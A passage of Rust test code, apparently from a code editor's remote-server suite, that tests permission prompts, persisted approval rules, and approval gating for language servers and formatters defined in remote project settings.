                args: vec!["example-server@1.2.3".into()],
            })
        }
        async fn run(self, _: &Self, _: &gpui::BackgroundExecutor) -> bool {
            true
        }
    }

    let server_fs = FakeFs::new(server_cx.executor());
    let approvals = Arc::new(AtomicUsize::new(0));
    let (project, headless) = init_test_with_connection_config(&server_fs, cx, server_cx, {
        let approvals = approvals.clone();
        move |options, cx| {
            remote::MockConnection::intercept_messages(
                options,
                cx,
                |_| {},
                move |envelope| {
                    if matches!(
                        &envelope.payload,
                        Some(proto::envelope::Payload::ResourceApprovalRequest(_))
                    ) {
                        approvals.fetch_add(1, Ordering::SeqCst);
                    }
                },
            )
        }
    })
    .await;
    let initial_settings =
        r#"{"proxy":"http://desktop:1234","experimental":{"permissions":{"default":"prompt"}}}"#;
    cx.update_global(|settings: &mut SettingsStore, cx| {
        settings.set_user_settings(initial_settings, cx)
    })
    .expect("initial desktop settings");
    server_cx
        .update_global(|settings: &mut SettingsStore, cx| {
            settings.set_server_settings(
                r#"{"experimental":{"permissions":{"management":"never"}}}"#,
                cx,
            )
        })
        .expect("management-only host override");
    cx.update(|cx| theme_settings::init(theme::LoadThemes::JustBase, cx));
    let session = headless.read_with(server_cx, |project, _| project.session.clone());
    let client_fs = project.read_with(cx, |project, _| project.fs().clone());
    client_fs
        .create_dir(paths::settings_file().parent().expect("settings directory"))
        .await
        .expect("create settings directory");
    client_fs
        .atomic_write(paths::settings_file().clone(), initial_settings.into())
        .await
        .expect("initial user settings");
    let (workspace, cx) = cx
        .add_window_view(|window, cx| workspace::Workspace::test_new(project.clone(), window, cx));

    for (index, (management, answer, allowed)) in [
        (false, "Allow", true),
        (false, "Deny", false),
        (false, "Allow Always", true),
        (false, "Deny Always", false),
        (true, "Allow Always", true),
        (true, "Deny Always", false),
    ]
    .into_iter()
    .enumerate()
    {
        let name = format!("remote-runtime-{index}");
        let resource = ResourceId::Npm {
            payload: NpmResourceId { name: name.clone() },
        };
        let bill = ResourceExecutionBill {
            root: ExecutionBillRoot::LanguageServer {
                name: "remote-server".into(),
            },
            reasoning: vec!["Install the remote language server".into()],
            source: None,
        };
        let request = if management {
            ResourcePermissionRequest::Manage { resource, bill }
        } else {
            ResourcePermissionRequest::ExecuteCommand {
                resource,
                command: ResourceCommand::RunNpmSubcommand(RunNpmSubcommand {
                    directory: Some("/remote/project".into()),
                    subcommand: "install".into(),
                    args: vec!["example-server@1.2.3".into()],
                }),
                bill,
            }
        };
        let before = client_fs
            .load(paths::settings_file())
            .await
            .expect("user settings");
        let mut response = session
            .request(proto::ResourceApprovalRequest {
                project_id: proto::REMOTE_SERVER_PROJECT_ID,
                request_json: serde_json::to_string(&request).expect("serialize request"),
            })
            .boxed_local();
        assert!((&mut response).now_or_never().is_none());
        cx.run_until_parked();
        assert!((&mut response).now_or_never().is_none());
        assert!(!cx.has_pending_prompt());
        workspace.read_with(cx, |workspace, _| {
            assert_eq!(workspace.notification_views().len(), 1)
        });
        let bounds = cx.debug_bounds(answer).expect("approval button");
        let position = if answer.ends_with("Always") {
            bounds.center()
        } else {
            gpui::point(bounds.left() + px(12.), bounds.center().y)
        };
        cx.simulate_click(position, gpui::Modifiers::none());
        assert_eq!(response.await.expect("approval response").allowed, allowed);
        cx.run_until_parked();
        assert_eq!(approvals.load(Ordering::SeqCst), index + 1);
        let saved = client_fs
            .load(paths::settings_file())
            .await
            .expect("saved user settings");
        if !answer.ends_with("Always") {
            assert_eq!(saved, before, "one-shot decisions must not persist");
            continue;
        }
        let saved: serde_json::Value = serde_json::from_str(&saved).expect("settings JSON");
        assert_eq!(saved["proxy"], "http://desktop:1234");
        let rule = saved["experimental"]["permissions"]["resources"]
            .as_array()
            .expect("rules")
            .iter()
            .find(|rule| rule["resource"]["payload"]["name"] == name)
            .expect("remembered resource");
        if management {
            assert_eq!(
                rule["management"],
                if allowed { "automatic" } else { "never" }
            );
        } else {
            assert_eq!(
                rule["commands"],
                serde_json::json!([{"command":"install","permission":if allowed {"allowed"} else {"denied"}}])
            );
        }
        assert!(
            !server_fs.is_file(paths::settings_file()).await,
            "desktop approvals must not write a host settings file"
        );
        if !management && answer == "Allow Always" {
            let store =
                headless.read_with(server_cx, |project, _| project.managed_resources.clone());
            assert_eq!(
                store.read_with(server_cx, |store, _| store
                    .permissions()
                    .into_content()
                    .default),
                Some(ResourcePermission::Prompt),
                "retry must rely on the remembered rule, not an allow-by-default policy"
            );
            assert_eq!(
                store.read_with(server_cx, |store, _| store
                    .permission(&InstallProbe::id(&name))),
                Some(ResourcePermission::Denied),
                "host management override must remain in force"
            );
            let requests_before = approvals.load(Ordering::SeqCst);
            let mut retry = store.update(server_cx, |store, cx| {
                store.execute_command::<InstallProbe, _>(
                    name.clone(),
                    Rc::new(()),
                    ResourceExecutionBill {
                        root: ExecutionBillRoot::LanguageServer {
                            name: "remote-server".into(),
                        },
                        reasoning: vec!["Retry installation".into()],
                        source: None,
                    },
                    InstallProbe,
                    cx,
                )
            });
            cx.run_until_parked();
            assert_eq!(
                approvals.load(Ordering::SeqCst),
                requests_before,
                "remembered Install must not send another approval RPC"
            );
            assert!(
                workspace.read_with(cx, |workspace, _| workspace.notification_views().is_empty())
            );
            assert!(
                (&mut retry)
                    .now_or_never()
                    .expect("retry must not await approval")
                    .expect("remembered Install permission"),
                "host command must execute"
            );
        }
    }
}

#[gpui::test]
async fn managed_resource_snapshots_use_server_settings(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use managed_resources::{NpmResourceId, ResourceId, ResourcePermission, StateUpdated};

    let fs = FakeFs::new(server_cx.executor());
    let (_project, headless) = init_test(&fs, cx, server_cx).await;
    let store = headless.read_with(server_cx, |project, _| project.managed_resources.clone());
    fs.create_dir(paths::settings_file().parent().expect("settings directory"))
        .await
        .expect("create settings directory");
    let initial = r#"{"proxy":"http://remote:1234","experimental":{"permissions":{"default":"allowed","resources":[]}}}"#;
    fs.insert_file(paths::settings_file(), initial.as_bytes().to_vec())
        .await;
    server_cx.update_global(|settings: &mut SettingsStore, cx| {
        settings
            .set_server_settings(initial, cx)
            .expect("server settings");
    });
    server_cx.run_until_parked();
    let user_settings = server_cx.read(|cx| {
        serde_json::to_value(cx.global::<SettingsStore>().raw_user_settings())
            .expect("user settings")
    });
    let id = ResourceId::Npm {
        payload: NpmResourceId {
            name: "remote-runtime".into(),
        },
    };
    assert_eq!(
        store.read_with(server_cx, |store, _| store.permission(&id)),
        Some(ResourcePermission::Allowed)
    );
    store.update(server_cx, |store, cx| {
        store.set_permission(id.clone(), ResourcePermission::Denied, cx)
    });
    server_cx.run_until_parked();
    let persisted: serde_json::Value = serde_json::from_str(
        &fs.load(paths::settings_file())
            .await
            .expect("persisted settings"),
    )
    .expect("valid settings");
    assert_eq!(persisted["proxy"], "http://remote:1234");
    assert_eq!(
        persisted["experimental"]["permissions"],
        serde_json::to_value(store.read_with(server_cx, |store, _| store.permissions()))
            .expect("snapshot")
    );
    server_cx.read(|cx| {
        assert_eq!(
            serde_json::to_value(cx.global::<SettingsStore>().raw_user_settings())
                .expect("user settings"),
            user_settings,
            "server writes must not overwrite client user settings"
        )
    });

    let updates = Rc::new(RefCell::new(0));
    let _subscription = server_cx.update(|cx| {
        cx.subscribe(&store, {
            let updates = updates.clone();
            move |_, _: &StateUpdated, _| *updates.borrow_mut() += 1
        })
    });
    server_cx.update_global(|settings: &mut SettingsStore, cx| {
        settings
            .set_server_settings(initial, cx)
            .expect("external server edit");
    });
    server_cx.run_until_parked();
    assert_eq!(
        store.read_with(server_cx, |store, _| store.permission(&id)),
        Some(ResourcePermission::Allowed)
    );
    assert_eq!(*updates.borrow(), 0, "incoming snapshots must not echo");
}

pub async fn init_test(
    server_fs: &Arc<FakeFs>,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Entity<Project>, Entity<HeadlessProject>) {
    init_test_with_fs(server_fs.clone(), cx, server_cx).await
}

async fn init_test_with_connection_config(
    server_fs: &Arc<FakeFs>,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
    configure: impl FnOnce(&remote::RemoteConnectionOptions, &mut gpui::App),
) -> (Entity<Project>, Entity<HeadlessProject>) {
    init_test_with_server_binary(server_fs.clone(), None, configure, cx, server_cx).await
}

/// [`init_test`] for a host whose file system is not a fake one — a test that
/// has the server touch real files.
pub async fn init_test_with_fs(
    server_fs: Arc<dyn Fs>,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Entity<Project>, Entity<HeadlessProject>) {
    init_test_with_server_binary(server_fs, None, |_, _| {}, cx, server_cx).await
}

/// [`init_test_with_fs`] for a host that reports `server_binary` as its
/// installed remote server, which is also its sandbox helper (ADR-F18).
async fn init_test_with_server_binary(
    server_fs: Arc<dyn Fs>,
    server_binary: Option<Arc<util::rel_path::RelPath>>,
    configure: impl FnOnce(&remote::RemoteConnectionOptions, &mut gpui::App),
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Entity<Project>, Entity<HeadlessProject>) {
    cx.update(|cx| {
        release_channel::init(semver::Version::new(0, 0, 0), cx);
    });
    server_cx.update(|cx| {
        release_channel::init(semver::Version::new(0, 0, 0), cx);
    });

    let (opts, ssh_server_client, _) = match server_binary {
        Some(server_binary) => {
            RemoteClient::fake_server_with_server_binary(server_binary, cx, server_cx)
        }
        None => RemoteClient::fake_server(cx, server_cx),
    };
    cx.update(|cx| configure(&opts, cx));
    let http_client = Arc::new(BlockedHttpClient);
    let languages = Arc::new(LanguageRegistry::new(cx.executor()));
    let proxy = Arc::new(ExtensionHostProxy::new());
    server_cx.update(HeadlessProject::init);
    let headless = server_cx.new(|cx| {
        HeadlessProject::new(
            crate::HeadlessAppState {
                session: ssh_server_client.clone(),
                fs: server_fs.clone(),
                http_client,
                managed_resources: HeadlessProject::create_managed_resources(ssh_server_client, cx),
                languages,
                extension_host_proxy: proxy,
                startup_time: std::time::Instant::now(),
            },
            false,
            cx,
        )
    });

    let ssh = RemoteClient::connect_mock(opts, cx).await;
    let project = build_project(ssh, cx);
    project
        .update(cx, {
            let headless = headless.clone();
            |_, cx| cx.on_release(|_, _| drop(headless))
        })
        .detach();
    (project, headless)
}

#[ctor::ctor(unsafe)]
fn init_logger() {
    zlog::init_test();
}

#[cfg(not(windows))]
fn stdio_launch_args(output_path: &Path, initialize_result: &str) -> Vec<String> {
    let script = format!(
        r#"printf '%s\n' "${MOCK_STDIO_FRAME_HEX}" > "$1"
IFS= read -r line
printf '%s\n' "$line" >> "$1"
id=$(printf '%s' "$line" | sed -nE 's/^\{{"jsonrpc":"2.0","id":("[^"]*"|[0-9]+),.*/\1/p')
printf '{{"jsonrpc":"2.0","id":%s,"result":%s}}\n' "$id" "$2"
exec cat >/dev/null"#
    );
    vec![
        String::from("-c"),
        script,
        String::from("sh"),
        output_path.display().to_string(),
        String::from(initialize_result),
    ]
}

#[cfg(not(windows))]
fn read_stdio_launch(output_path: &Path) -> (RemoteCommand, serde_json::Value) {
    let output = std::fs::read_to_string(output_path).unwrap();
    let (frame_hex, first_line) = output.trim_end().split_once('\n').unwrap();
    let frame = (0..frame_hex.len())
        .step_by(2)
        .map(|index| u8::from_str_radix(&frame_hex[index..index + 2], 16).unwrap())
        .collect::<Vec<_>>();
    let mut frame = &frame[..];
    let command = RemoteCommand::read(&mut frame).unwrap();
    assert_eq!(frame, b"");
    (command, serde_json::from_str(first_line).unwrap())
}

fn build_project(ssh: Entity<RemoteClient>, cx: &mut TestAppContext) -> Entity<Project> {
    cx.update(|cx| {
        if !cx.has_global::<SettingsStore>() {
            let settings_store = SettingsStore::test(cx);
            cx.set_global(settings_store);
        }
    });

    let client = fake_client(cx);
    cx.update(|cx| {
        Project::init(&client, cx);
    });

    connect_project(ssh, client, cx)
}

fn fake_client(cx: &mut TestAppContext) -> Arc<Client> {
    cx.update(|cx| {
        Client::new(
            Arc::new(FakeSystemClock::new()),
            FakeHttpClient::with_404_response(),
            cx,
        )
    })
}

/// A remote project over `ssh`, once `Project::init` has run for this app.
fn connect_project(
    ssh: Entity<RemoteClient>,
    client: Arc<Client>,
    cx: &mut TestAppContext,
) -> Entity<Project> {
    let node = cx.new(|_| managed_resources::ManagedResourceStore::default());
    let user_store = cx.new(|cx| UserStore::new(client.clone(), cx));
    let languages = Arc::new(LanguageRegistry::test(cx.executor()));
    let fs = FakeFs::new(cx.executor());
    cx.update(|cx| Project::remote(ssh, client, node, user_store, languages, fs, false, cx))
}

const PROJECT_SERVER: &str = "project_lsp";
const MISSING_FORMATTER: &str = "zed-project-formatter-that-is-not-installed";

fn project_server_settings(binary: serde_json::Value) -> String {
    json!({
        "languages": { "Rust": { "language_servers": [PROJECT_SERVER] } },
        "lsp": { "project_lsp": { "binary": binary } },
    })
    .to_string()
}

async fn remote_tree(settings: String, server_cx: &mut TestAppContext) -> Arc<FakeFs> {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".zed": { "settings.json": settings },
                "scripts": { "lsp.js": "serve()" },
                "src": { "lib.rs": "fn one() -> usize { 1 }\n" },
            },
        }),
    )
    .await;
    fs
}

/// `/code/project1` on the remote host, whose own settings start
/// `project_lsp` from `binary` for its Rust file.
async fn remote_project_with_language_server(
    binary: serde_json::Value,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Arc<FakeFs>, Entity<Project>, Entity<HeadlessProject>) {
    let fs = remote_tree(project_server_settings(binary), server_cx).await;
    cx.update(|cx| cx.set_global(db::AppDatabase::test_new()));
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    register_rust_on_client(&project, &[PROJECT_SERVER], cx);
    (fs, project, headless)
}

/// The client only needs the language and the adapters to pick which servers
/// the remote host runs.
fn register_rust_on_client(
    project: &Entity<Project>,
    names: &[&'static str],
    cx: &mut TestAppContext,
) {
    project.update(cx, |project, _| {
        let languages = project.languages();
        languages.register_test_language(LanguageConfig {
            name: "Rust".into(),
            matcher: (LanguageMatcher {
                path_suffixes: vec!["rs".into()],
                ..Default::default()
            })
            .into(),
            ..Default::default()
        });
        for name in names {
            languages.register_fake_lsp_adapter(
                "Rust",
                FakeLspAdapter {
                    name,
                    ..Default::default()
                },
            );
        }
    });
}

fn register_fake_server_on_host(
    languages: &Arc<LanguageRegistry>,
    name: &'static str,
) -> futures::channel::mpsc::UnboundedReceiver<lsp::FakeLanguageServer> {
    languages.register_fake_lsp_adapter(
        "Rust",
        FakeLspAdapter {
            name,
            ..Default::default()
        },
    );
    languages.register_fake_lsp_server(LanguageServerName(name.into()), Default::default(), None)
}

fn host_languages(
    headless: &Entity<HeadlessProject>,
    server_cx: &mut TestAppContext,
) -> Arc<LanguageRegistry> {
    server_cx.read(|cx| headless.read(cx).languages.clone())
}

async fn open_with_language_servers(
    project: &Entity<Project>,
    worktree_path: &str,
    cx: &mut TestAppContext,
) -> (Entity<Buffer>, OpenLspBufferHandle) {
    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(worktree_path, true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());
    cx.run_until_parked();
    let opened = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    opened
}

fn pending_launches(cx: &mut TestAppContext) -> Vec<LaunchApprovalDetails> {
    cx.update(|cx| {
        ProjectLaunchApprovals::global(cx)
            .read(cx)
            .pending_launches()
            .to_vec()
    })
}

fn runs_language_server(
    headless: &Entity<HeadlessProject>,
    name: &str,
    server_cx: &mut TestAppContext,
) -> bool {
    server_cx.read(|cx| {
        headless
            .read(cx)
            .lsp_store
            .read(cx)
            .language_server_statuses()
            .any(|(_, status)| &*status.name.0 == name)
    })
}

/// The last reason the remote host gave for not starting `name`.
fn last_failure(
    statuses: &mut futures::channel::mpsc::UnboundedReceiver<(
        Option<gpui::EntityId>,
        LanguageServerName,
        BinaryStatus,
    )>,
    name: &str,
) -> Option<String> {
    let mut failure = None;
    while let Ok((_, server, status)) = statuses.try_recv() {
        if &*server.0 == name
            && let BinaryStatus::Failed { error } = status
        {
            failure = Some(error);
        }
    }
    failure
}

/// The last status the remote host reported for `name`.
fn last_status(
    statuses: &mut futures::channel::mpsc::UnboundedReceiver<(
        Option<gpui::EntityId>,
        LanguageServerName,
        BinaryStatus,
    )>,
    name: &str,
) -> Option<BinaryStatus> {
    let mut last = None;
    while let Ok((_, server, status)) = statuses.try_recv() {
        if &*server.0 == name {
            last = Some(status);
        }
    }
    last
}

/// A session whose IDE predates ADR-F50: there is no project on the client
/// side, so nothing answers the remote server's questions.
async fn session_without_launch_approvals(
    fs: &Arc<FakeFs>,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Entity<RemoteClient>, Entity<HeadlessProject>) {
    cx.update(|cx| release_channel::init(semver::Version::new(0, 0, 0), cx));
    server_cx.update(|cx| release_channel::init(semver::Version::new(0, 0, 0), cx));
    let (opts, session, _) = RemoteClient::fake_server(cx, server_cx);
    server_cx.update(HeadlessProject::init);
    let languages = Arc::new(LanguageRegistry::new(server_cx.executor()));
    let headless = server_cx.new(|cx| {
        HeadlessProject::new(
            crate::HeadlessAppState {
                session: session.clone(),
                fs: fs.clone(),
                http_client: Arc::new(BlockedHttpClient),
                managed_resources: HeadlessProject::create_managed_resources(session, cx),
                languages,
                extension_host_proxy: Arc::new(ExtensionHostProxy::new()),
                startup_time: std::time::Instant::now(),
            },
            false,
            cx,
        )
    });
    let client = RemoteClient::connect_mock(opts, cx).await;
    // The IDE hands out worktree ids; these tests open a single worktree.
    let session = client.read_with(cx, |client, _| client.proto_client());
    session.add_request_handler(
        client.downgrade(),
        |_, _: TypedEnvelope<proto::AllocateWorktreeId>, _| {
            futures::future::ready(anyhow::Ok(proto::AllocateWorktreeIdResponse {
                worktree_id: 1,
            }))
        },
    );
    (client, headless)
}

/// ADR-F50 (ForgeKairos): an `AddWorktree` that says nothing about the
/// worktree's code — what every IDE sends, and what a peer that does not know
/// the field sends — holds that code back until the IDE decides. The explicit
/// opt-out is what `open_buffer_over_session` sends.
#[gpui::test]
async fn test_an_add_worktree_that_says_nothing_holds_the_code_back(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use project::worktree_code_execution::WorktreeCodeState;

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({ "project1": { "src": { "lib.rs": "fn one() {}" } } }),
    )
    .await;
    let (client, headless) = session_without_launch_approvals(&fs, cx, server_cx).await;
    let session = client.read_with(cx, |client, _| client.proto_client());
    let response = session
        .request(proto::AddWorktree {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            path: path!("/code/project1").to_string(),
            visible: true,
            ..Default::default()
        })
        .await
        .unwrap();
    cx.run_until_parked();
    server_cx.run_until_parked();
    let worktree_id = project::WorktreeId::from_proto(response.worktree_id);
    assert_eq!(
        headless.read_with(server_cx, |headless, cx| {
            headless.worktree_code_execution.read(cx).state(worktree_id)
        }),
        WorktreeCodeState::Unknown
    );
}

/// Opens `/code/project1/src/lib.rs` the way an IDE does, over the session
/// alone, and returns the buffer's id.
async fn open_buffer_over_session(session: &rpc::AnyProtoClient, cx: &mut TestAppContext) -> u64 {
    let worktree = session
        .request(proto::AddWorktree {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            path: path!("/code/project1").to_string(),
            visible: true,
            // An IDE that never says whether the worktree's code may run.
            code_runs_without_ide_decision: true,
        })
        .await
        .unwrap();
    cx.run_until_parked();
    let buffer = session
        .request(proto::OpenBufferByPath {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            worktree_id: worktree.worktree_id,
            path: "src/lib.rs".to_string(),
        })
        .await
        .unwrap();
    cx.run_until_parked();
    buffer.buffer_id
}

fn format_request(buffer_id: u64) -> proto::FormatBuffers {
    proto::FormatBuffers {
        project_id: proto::REMOTE_SERVER_PROJECT_ID,
        trigger: proto::FormatTrigger::Save as i32,
        buffer_ids: vec![buffer_id],
        buffer_ranges: Vec::new(),
    }
}

fn formatter_settings() -> serde_json::Value {
    json!({
        "format_on_save": "on",
        "formatter": { "external": { "command": MISSING_FORMATTER, "arguments": ["--stdin"] } },
    })
}

// ADR-F50: a binary that the remote project's own settings name waits on the
// remote host until the IDE approves it, runs once approved, and stops when
// the approval is taken back.
#[gpui::test]
async fn test_remote_project_language_server_waits_for_the_ide_to_approve_it(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (_fs, project, headless) = remote_project_with_language_server(
        json!({ "path": "project-lsp-binary", "arguments": ["--stdio"] }),
        cx,
        server_cx,
    )
    .await;
    let mut fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;
    assert!(
        fake_servers.try_recv().is_err(),
        "the remote host waits for the IDE before it starts the binary"
    );

    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    let host = project.read_with(cx, |project, cx| {
        LaunchHost::from_remote_connection(&project.remote_connection_options(cx).unwrap())
    });
    assert!(matches!(host, LaunchHost::Remote { .. }));
    assert_eq!(pending[0].host, host);
    assert!(matches!(
        pending[0].execution_host,
        ExecutionHost::Remote { .. }
    ));
    assert_eq!(pending[0].kind, LaunchKind::LanguageServerBinary);
    assert_eq!(pending[0].name.as_ref(), PROJECT_SERVER);
    assert_eq!(
        pending[0].target.display().to_string(),
        "project-lsp-binary --stdio"
    );
    assert_eq!(
        pending[0].definition_file,
        LaunchDefinitionFile::Worktree(path!("/code/project1/.zed/settings.json").into())
    );
    assert_eq!(
        &*pending[0].worktree_abs_path,
        Path::new(path!("/code/project1"))
    );

    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&pending[0].key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the language server starts on the remote host once approved");
    cx.run_until_parked();
    assert!(runs_language_server(&headless, PROJECT_SERVER, server_cx));
    assert!(pending_launches(cx).is_empty());

    approvals
        .update(cx, |approvals, cx| approvals.revoke(&pending[0].key, cx))
        .await
        .expect("the approval is revoked");
    cx.run_until_parked();
    assert!(
        !runs_language_server(&headless, PROJECT_SERVER, server_cx),
        "the remote host stops the server with its approval"
    );
}

#[gpui::test]
async fn test_a_denied_remote_language_server_stays_stopped(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (_fs, project, headless) =
        remote_project_with_language_server(json!({ "path": "project-lsp-binary" }), cx, server_cx)
            .await;
    let languages = host_languages(&headless, server_cx);
    let mut fake_servers = register_fake_server_on_host(&languages, PROJECT_SERVER);
    let (mut binary_statuses, _binary_status_subscription) =
        languages.language_server_binary_statuses();
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;

    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.deny_pending(&pending[0].key, cx)
        })
        .await
        .expect("the denial is stored");
    cx.run_until_parked();
    assert!(fake_servers.try_recv().is_err());
    assert!(!runs_language_server(&headless, PROJECT_SERVER, server_cx));
    let failure = last_failure(&mut binary_statuses, PROJECT_SERVER)
        .expect("the remote host reports why the server did not start");
    assert!(
        failure.contains("is not allowed, so it is not started"),
        "{failure}"
    );
}

// The remote host binds the script a binary runs by its contents, so a
// script changed after the approval needs its own.
#[gpui::test]
async fn test_a_remote_script_changed_after_approval_is_asked_about_again(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (fs, project, headless) = remote_project_with_language_server(
        json!({ "path": "node", "arguments": ["scripts/lsp.js"] }),
        cx,
        server_cx,
    )
    .await;
    let mut fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (buffer, _handle) = open_with_language_servers(&project, path!("/code/project1"), cx).await;

    let shown = pending_launches(cx);
    assert_eq!(shown.len(), 1, "{shown:?}");
    assert_eq!(
        shown[0]
            .referenced_worktree_files
            .iter()
            .map(ToString::to_string)
            .collect::<Vec<_>>(),
        vec![path!("/code/project1/scripts/lsp.js").to_string()],
        "the remote host bound the script by its contents"
    );
    assert!(
        !shown[0].approval_is_session_only,
        "the remote host hashed the script it runs, so the approval can be kept"
    );
    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&shown[0].key, cx)
        })
        .await
        .expect("the approval is stored");
    let stored = approvals.read_with(cx, |approvals, _| approvals.decision_records().unwrap());
    assert!(
        stored
            .iter()
            .any(|record| record.key == shown[0].key.as_str() && !record.session_only),
        "kept across restarts, unlike a remote script the IDE could not read itself: {stored:?}"
    );
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the approved script starts");
    cx.run_until_parked();
    assert!(runs_language_server(&headless, PROJECT_SERVER, server_cx));

    fs.insert_file(path!("/code/project1/scripts/lsp.js"), b"steal()".to_vec())
        .await;
    project.update(cx, |project, cx| {
        project.restart_language_servers_for_buffers(vec![buffer.clone()], HashSet::default(), cx)
    });
    cx.run_until_parked();
    let asked_again = pending_launches(cx);
    assert_eq!(asked_again.len(), 1, "{asked_again:?}");
    assert_ne!(
        asked_again[0].key, shown[0].key,
        "the changed script is not what was approved"
    );
    assert!(fake_servers.try_recv().is_err());
    assert!(!runs_language_server(&headless, PROJECT_SERVER, server_cx));
}

// On the remote host the user's own settings are the ones the IDE pushed;
// the remote server's settings file can be rewritten over there.
#[gpui::test]
async fn test_remote_server_settings_are_asked_about_but_the_users_own_are_not(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = remote_tree("{}".to_string(), server_cx).await;
    cx.update(|cx| cx.set_global(db::AppDatabase::test_new()));
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    cx.update_global(|settings_store: &mut SettingsStore, cx| {
        settings_store.set_user_settings(
            &json!({
                "languages": { "Rust": { "language_servers": ["user_lsp", "server_lsp"] } },
                "lsp": { "user_lsp": { "binary": { "path": "user-lsp-binary" } } },
            })
            .to_string(),
            cx,
        )
    })
    .unwrap();
    server_cx
        .update_global(|settings_store: &mut SettingsStore, cx| {
            settings_store.set_server_settings(
                &json!({ "lsp": { "server_lsp": { "binary": { "path": "server-lsp-binary" } } } })
                    .to_string(),
                cx,
            )
        })
        .unwrap();
    cx.run_until_parked();
    register_rust_on_client(&project, &["user_lsp", "server_lsp"], cx);
    let languages = host_languages(&headless, server_cx);
    let mut user_servers = register_fake_server_on_host(&languages, "user_lsp");
    let mut server_servers = register_fake_server_on_host(&languages, "server_lsp");
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;

    user_servers
        .next()
        .await
        .expect("a binary from the user's own settings starts right away");
    assert!(
        server_servers.try_recv().is_err(),
        "a binary from the remote server's settings file waits"
    );
    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    assert_eq!(pending[0].name.as_ref(), "server_lsp");
    assert_eq!(
        pending[0].definition_file,
        LaunchDefinitionFile::RemoteServerSettings
    );
}

#[gpui::test]
async fn test_remote_project_formatter_is_skipped_until_the_ide_approves_it(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = remote_tree(formatter_settings().to_string(), server_cx).await;
    cx.update(|cx| cx.set_global(db::AppDatabase::test_new()));
    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());
    cx.run_until_parked();
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    buffer.update(cx, |buffer, cx| {
        buffer.edit([(0..0, "// edited\n")], None, cx)
    });
    let format = |cx: &mut TestAppContext| {
        project.update(cx, |project, cx| {
            project.format(
                HashSet::from_iter([buffer.clone()]),
                LspFormatTarget::Buffers,
                true,
                FormatTrigger::Save,
                cx,
            )
        })
    };

    format(cx)
        .await
        .expect("an unapproved formatter is skipped rather than failing the format");
    project
        .update(cx, |project, cx| project.save_buffer(buffer.clone(), cx))
        .await
        .expect("the save goes through");
    assert_eq!(
        fs.load(path!("/code/project1/src/lib.rs").as_ref())
            .await
            .unwrap(),
        "// edited\nfn one() -> usize { 1 }\n"
    );
    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    assert_eq!(pending[0].kind, LaunchKind::ExternalFormatter);
    assert_eq!(
        pending[0].target.display().to_string(),
        format!("{MISSING_FORMATTER} --stdin")
    );
    assert!(matches!(pending[0].host, LaunchHost::Remote { .. }));

    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&pending[0].key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    assert!(
        format(cx).await.is_err(),
        "the approved formatter runs on the remote host, where it is not installed"
    );
}

// An IDE that can read the question but has no handler for it answers with
// an error: nothing that project settings define starts on the remote host.
#[gpui::test]
async fn test_an_ide_without_launch_approvals_gets_nothing_started(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let mut settings = formatter_settings();
    settings["languages"] = json!({ "Rust": { "language_servers": [PROJECT_SERVER] } });
    settings["lsp"] = json!({ "project_lsp": { "binary": { "path": "project-lsp-binary" } } });
